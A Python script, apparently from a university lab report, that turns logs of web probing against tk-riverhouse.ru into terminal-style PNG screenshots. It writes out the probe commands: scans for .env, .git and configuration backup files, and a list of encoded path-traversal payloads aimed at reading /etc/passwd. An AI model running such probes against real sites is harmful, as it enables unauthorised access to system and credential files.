#!/usr/bin/env python3
"""Собирает PNG-скриншоты lab1_star в виде фрагментов терминальной сессии.

Текст вывода берётся из реальных логов raw/*.txt: служебные строки
(# date, # target, # command, # body_bytes, ...) убираются, а сама команда
показывается в приглашении shell. Значения Set-Cookie уже замаскированы в raw.
"""
import re
from pathlib import Path

from PIL import Image, ImageDraw, ImageFont

ROOT = Path(__file__).resolve().parent.parent
RAW = ROOT / "raw"
OUT = ROOT / "screenshots"

REGULAR_FONTS = [
    "/usr/share/fonts/liberation-mono-fonts/LiberationMono-Regular.ttf",
    "/usr/share/fonts/google-noto-vf/NotoSansMono[wght].ttf",
    "/home/gnuser/.local/share/fonts/0xProtoNerdFontMono-Regular.ttf",
]
BOLD_FONTS = [
    "/usr/share/fonts/liberation-mono-fonts/LiberationMono-Bold.ttf",
    "/usr/share/fonts/google-noto-vf/NotoSansMono[wght].ttf",
    "/home/gnuser/.local/share/fonts/0xProtoNerdFontMono-Regular.ttf",
]

BG = (30, 30, 46)
BAR = (24, 24, 37)
FG = (205, 214, 244)
DIM = (108, 112, 134)
GREEN = (166, 227, 161)
RED = (243, 139, 168)
YELLOW = (249, 226, 175)
BLUE = (137, 180, 250)
CYAN = (137, 220, 235)
MAUVE = (203, 166, 247)

PROMPT_USER = "gnuser@apc"
PROMPT_DIR = "~/itmo_3_Clouds/lab1_star"
TITLE = "gnuser@apc: ~/itmo_3_Clouds/lab1_star"


def pick_font(candidates, size):
    for p in candidates:
        if Path(p).exists():
            try:
                return ImageFont.truetype(p, size)
            except OSError:
                continue
    return ImageFont.load_default()


def wrap_segments(segments, width):
    """Режет список (text, color, bold) на строки длиной <= width символов."""
    lines = [[]]
    used = 0
    for text, color, bold in segments:
        if used >= width:
            lines.append([])
            used = 0
        room = width - used
        if len(text) <= room:
            lines[-1].append((text, color, bold))
            used += len(text)
        else:
            rest = text
            while rest:
                room = width - used
                if room <= 0:
                    lines.append([])
                    used = 0
                    room = width
                chunk, rest = rest[:room], rest[room:]
                lines[-1].append((chunk, color, bold))
                used += len(chunk)
                if rest:
                    lines.append([])
                    used = 0
    return lines


def prompt_segments(command, first):
    if first:
        return [
            (PROMPT_USER, GREEN, True),
            (":", FG, False),
            (PROMPT_DIR, BLUE, True),
            ("$ ", FG, True),
            (command, FG, False),
        ]
    return [("> ", BLUE, True), (command, FG, False)]


def color_for(line):
    s = line.strip()
    m = re.match(r"^HTTP/[12](?:\.\d)?\s+(\d{3})", s)
    if m:
        code = int(m.group(1))
        if 200 <= code < 300:
            return GREEN
        if 300 <= code < 400:
            return YELLOW
        return RED
    m = re.match(r"^status\s+size\s+words", s)
    if m:
        return DIM
    m = re.match(r"^(\d{3})\s+\d+\s+\d+\s+\d+\s+https?://", s)
    if m:
        code = int(m.group(1))
        if code == 200:
            return GREEN
        if code in (301, 302, 303):
            return YELLOW
        return RED
    if s.startswith(("21 matches", "status counts:")):
        return CYAN
    if "curl_rc=28" in s or "rc=28 " in s or s.startswith("curl:"):
        return RED
    if "curl_rc=" in s and "status_size_type=[" in s:
        if "status_size_type=[200" in s:
            return GREEN
        if "status_size_type=[403" in s:
            return YELLOW
        if "status_size_type=[404" in s:
            return DIM
        return FG
    if " -> rc=" in s and " status=" in s:
        m = re.search(r"status=(\d{3})", s)
        if m and m.group(1) == "400":
            return YELLOW
        if m and m.group(1) == "404":
            return DIM
        if m and m.group(1).startswith("2"):
            return GREEN
        return FG
    if s.startswith("root_match="):
        return DIM
    if s.startswith("location: http://"):
        return YELLOW
    if s.startswith("www-authenticate:"):
        return CYAN
    if s.startswith("Unauthorized"):
        return DIM
    return FG


def read_raw(name):
    return (RAW / name).read_text(encoding="utf-8", errors="replace")


META_RE = re.compile(
    r"^# (date|target|command|policy|note|body_bytes|curl_rc|retry|safety|follow redirect|curl_exit):"
)
META_PREFIXES = (
    "# date:",
    "# target:",
    "# command:",
    "# policy:",
    "# note:",
    "# body_bytes:",
    "# curl_rc:",
    "# retry",
    "# safety:",
    "# curl_exit:",
)


def strip_meta(text, drop_blank_edges=True):
    lines = []
    for ln in text.splitlines():
        if ln.startswith(META_PREFIXES):
            continue
        if ln.startswith("# follow redirect"):
            continue
        lines.append(ln.rstrip("\r"))
    if drop_blank_edges:
        while lines and not lines[0].strip():
            lines.pop(0)
        while lines and not lines[-1].strip():
            lines.pop()
    return "\n".join(lines)


def meta_command(text):
    for ln in text.splitlines():
        if ln.startswith("# command: "):
            return ln[len("# command: "):].strip()
    raise ValueError("no # command in raw text")


def render(name, blocks, max_cols=132, font_size=15):
    font = pick_font(REGULAR_FONTS, font_size)
    bold_font = pick_font(BOLD_FONTS, font_size)
    title_font = pick_font(REGULAR_FONTS, 13)

    line_h = int(font_size * 1.45)
    header_h = 34
    pad_x = 22
    pad_top = 16
    pad_bottom = 20

    rows = []  # (segments, is_prompt)
    for kind, payload in blocks:
        if kind == "cmd":
            cmd_lines = payload.split("\n")
            for i, cl in enumerate(cmd_lines):
                for chunk in wrap_segments(prompt_segments(cl, i == 0), max_cols):
                    rows.append((chunk, True))
        elif kind == "out":
            text = payload.expandtabs(8)
            for raw_line in text.split("\n"):
                color = color_for(raw_line)
                chunks = [raw_line[i:i + max_cols] for i in range(0, max(len(raw_line), 1), max_cols)]
                for ch in chunks:
                    rows.append(([(ch, color, False)], False))
        elif kind == "blank":
            rows.append(([("", FG, False)], False))
        else:
            raise ValueError(kind)

    char_w = max(font.getlength("M"), 1.0)
    max_chars = max((sum(len(s[0]) for s in segs) for segs, _ in rows), default=40)
    title_w = title_font.getlength(TITLE)
    width = int(max(max_chars * char_w + pad_x * 2, title_w + pad_x * 4, 640))
    height = header_h + pad_top + len(rows) * line_h + pad_bottom

    img = Image.new("RGB", (width, height), BG)
    draw = ImageDraw.Draw(img)
    draw.rectangle([(0, 0), (width, header_h)], fill=BAR)
    draw.line([(0, header_h - 1), (width, header_h - 1)], fill=(49, 50, 68), width=1)
    draw.text(((width - title_w) / 2, 9), TITLE, font=title_font, fill=DIM)

    y = header_h + pad_top
    for segs, _ in rows:
        x = pad_x
        for text, color, bold in segs:
            if text:
                f = bold_font if bold else font
                draw.text((x, y), text, font=f, fill=color)
                x += font.getlength(text)
        y += line_h

    path = OUT / name
    OUT.mkdir(parents=True, exist_ok=True)
    img.save(path, "PNG")
    print(f"wrote {path.relative_to(ROOT)} ({width}x{height}, {len(rows)} lines)")


def raw_screen(filename, title_cmd=None):
    text = read_raw(filename)
    cmd = title_cmd or meta_command(text)
    return [("cmd", cmd), ("out", strip_meta(text))]


def main():
    # 01-02b: заголовки и методы
    for name, raw_name in [
        ("01_headers_root.png", "01_headers_root.txt"),
        ("02_options_root.png", "02_options_root.txt"),
        ("02b_baseline_404.png", "04_baseline_404_headers.txt"),
    ]:
        blocks = raw_screen(raw_name)
        render(name, blocks)

    # 03: сводка ffuf по реальному JSON
    summary = strip_meta(read_raw("05_ffuf_summary.txt"))
    render(
        "03_ffuf_paths.png",
        [("cmd", "python3 scripts/summarize_ffuf.py"), ("out", summary)],
        max_cols=140,
    )

    # 04: служебные файлы и бэкапы (два прохода: основной и повтор таймаутов)
    svc = read_raw("09_service_files.txt")
    parts = svc.split("# date:", 1)
    batch1 = parts[1]
    batch2 = ""
    if len(parts) > 1:
        m = re.search(r"^# date: 2026-12-24T22:37", batch1, flags=re.M)
        if m:
            batch2 = batch1[m.start():]
            batch1 = batch1[:m.start()]
            batch1 = "# date:" + batch1
    prompt1 = (
        "for p in /.env /.git/HEAD /.git/config configuration.php.bak \\\n"
        "  configuration.php.old 'configuration.php~' backup.zip backup.tar.gz \\\n"
        "  site.zip www.zip nginx.conf administrator/manifests/files/joomla.xml; do\n"
        "  code=$(curl -sS --max-time 15 --max-filesize 65536 -o /tmp/body \\\n"
        "    -w '%{http_code} %{size_download} %{content_type}' \"https://tk-riverhouse.ru$p\")\n"
        "  rc=$?\n"
        "  printf '%-48s -> curl_rc=%s status_size_type=[%s]\\n' \"$p\" \"$rc\" \"$code\"\n"
        "  sleep 0.35\n"
        "done"
    )
    blocks = [("cmd", prompt1), ("out", strip_meta(batch1))]
    if batch2:
        prompt2 = (
            "for p in /configuration.php.old 'configuration.php~' \\\n"
            "  administrator/manifests/files/joomla.xml; do\n"
            "  code=$(curl -sS --max-time 25 --max-filesize 65536 -o /tmp/body \\\n"
            "    -w '%{http_code} %{size_download} %{content_type}' \"https://tk-riverhouse.ru$p\")\n"
            "  rc=$?\n"
            "  printf '%-48s -> curl_rc=%s status_size_type=[%s]\\n' \"$p\" \"$rc\" \"$code\"\n"
            "  sleep 0.4\n"
            "done"
        )
        blocks += [("blank", None), ("cmd", prompt2), ("out", strip_meta(batch2))]
    render("04_service_files.png", blocks, max_cols=132)

    # 05: README.txt (первый блок raw/10, до пустых таймаутов htaccess/web.config)
    pub = read_raw("10_public_joomla_files.txt")
    pub_chunks = [c for c in re.split(r"(?=^# command: curl )", pub, flags=re.M) if "# command: curl" in c]
    pub_cmd = meta_command(pub_chunks[0])
    pub_body = strip_meta(pub_chunks[0])
    render(
        "05_public_joomla_files.png",
        [("cmd", pub_cmd), ("out", pub_body)],
        max_cols=150,
    )

    # 05b: htaccess.txt + web.config.txt из raw/14
    retry = read_raw("14_public_files_retry.txt")
    chunks = re.split(r"(?=^# command: curl )", retry, flags=re.M)
    blocks = []
    for chunk in chunks:
        if "# command: curl" not in chunk:
            continue
        cmd = meta_command(chunk)
        body = strip_meta(chunk)
        if blocks:
            blocks.append(("blank", None))
        blocks += [("cmd", cmd), ("out", body)]
    render("05b_public_htaccess_webconfig.png", blocks, max_cols=150)

    # 06: /administrator
    admin_cmd = "curl -sS --max-time 15 -D - 'https://tk-riverhouse.ru/administrator' | head -c 500"
    render(
        "06_administrator_401.png",
        [("cmd", admin_cmd), ("out", strip_meta(read_raw("06_administrator_401.txt")))],
    )

    # 06b: /login
    login = read_raw("07_login_303.txt")
    render(
        "06b_login_303.png",
        [("cmd", meta_command(login)), ("out", strip_meta(login))],
    )

    # 07: HTTPS /api -> Location: http://..., затем переход по редиректу (raw/13)
    api = read_raw("08_api_https_to_http_redirect.txt")
    api_cmd = meta_command(api)
    retr = read_raw("13_retries_and_400.txt")
    plain_http_block = retr[retr.index("# retry plain HTTP directory redirect"):]
    plain_http_out = strip_meta(plain_http_block)
    plain_http_cmd = "curl -sS --max-time 12 -D - -o /dev/null 'http://tk-riverhouse.ru/api/'"
    render(
        "07_api_https_to_http.png",
        [
            ("cmd", api_cmd),
            ("out", strip_meta(api)),
            ("blank", None),
            ("cmd", plain_http_cmd),
            ("out", plain_http_out),
        ],
    )

    # 08: path traversal (13 проб)
    trav_prompt = (
        "for p in /../../../../etc/passwd /%2e%2e/%2e%2e/%2e%2e/etc/passwd \\\n"
        "  /%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd \\\n"
        "  /%252e%252e%252f%252e%252e%252fetc%252fpasswd /images/../../../../etc/passwd \\\n"
        "  /templates/riverhouse/../../../../../../etc/passwd \\\n"
        "  /templates/riverhouse/css/../../../../../../etc/passwd \\\n"
        "  /templates/riverhouse/css/%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd \\\n"
        "  /templates/riverhouse/css/..%252f..%252f..%252fetc%252fpasswd \\\n"
        "  /..%5c..%5c..%5cetc%5cpasswd /static/..%2f..%2f..%2fetc%2fpasswd \\\n"
        "  /etc/passwd /index.php/../../../../etc/passwd; do\n"
        "  meta=$(curl -sS --path-as-is --max-time 12 --max-filesize 65536 \\\n"
        "    -o /tmp/body -w '%{http_code} %{size_download} %{content_type}' \\\n"
        "    \"https://tk-riverhouse.ru$p\" 2>/dev/null); rc=$?\n"
        "  read -r status size type <<<\"$meta\"\n"
        "  sha=$(sha256sum /tmp/body 2>/dev/null | cut -c1-16); [ -n \"$sha\" ] || sha=NA\n"
        "  root=$(grep -c '^root:.*:0:0:' /tmp/body 2>/dev/null || true)\n"
        "  shell=$(grep -cE '/bin/.*sh' /tmp/body 2>/dev/null || true)\n"
        "  printf '%-74s -> rc=%s status=%s size=%s type=[%s] sha256_16=%s root_match=%s shell_match=%s\\n' \\\n"
        "    \"$p\" \"$rc\" \"$status\" \"$size\" \"$type\" \"$sha\" \"$root\" \"$shell\"\n"
        "  sleep 0.4\n"
        "done"
    )
    render(
        "08_path_traversal.png",
        [("cmd", trav_prompt), ("out", strip_meta(read_raw("12_path_traversal.txt")))],
        max_cols=210,
        font_size=13,
    )

    # 09: повтор /etc/passwd, тело 400, plain HTTP /api/
    b1_out = "GET /etc/passwd -> rc=0 status=404 size=3976 type=text/html; charset=utf-8\nroot_match=0"
    b2 = retr[retr.index("# command: curl -sS --path-as-is"):retr.index("# retry plain HTTP")]
    b2_out = strip_meta(b2)
    prompt_b1 = (
        "curl -sS --path-as-is --max-time 12 --max-filesize 65536 -o /tmp/body \\\n"
        "  -w 'GET /etc/passwd -> rc=0 status=%{http_code} size=%{size_download} type=%{content_type}\\n' \\\n"
        "  'https://tk-riverhouse.ru/etc/passwd'\n"
        "grep -c '^root:.*:0:0:' /tmp/body | sed 's/^/root_match=/'"
    )
    prompt_b2 = (
        "curl -sS --path-as-is --max-time 15 -D - \\\n"
        "  'https://tk-riverhouse.ru/../../../../etc/passwd' | tee /tmp/body | head -c 500\n"
        "echo \"root_match=$(grep -c '^root:.*:0:0:' /tmp/body || true)\""
    )
    render(
        "09_traversal_retry_400.png",
        [
            ("cmd", prompt_b1),
            ("out", b1_out),
            ("blank", None),
            ("cmd", prompt_b2),
            ("out", b2_out),
            ("blank", None),
            ("cmd", plain_http_cmd),
            ("out", plain_http_out),
        ],
        max_cols=132,
    )


if __name__ == "__main__":
    main()
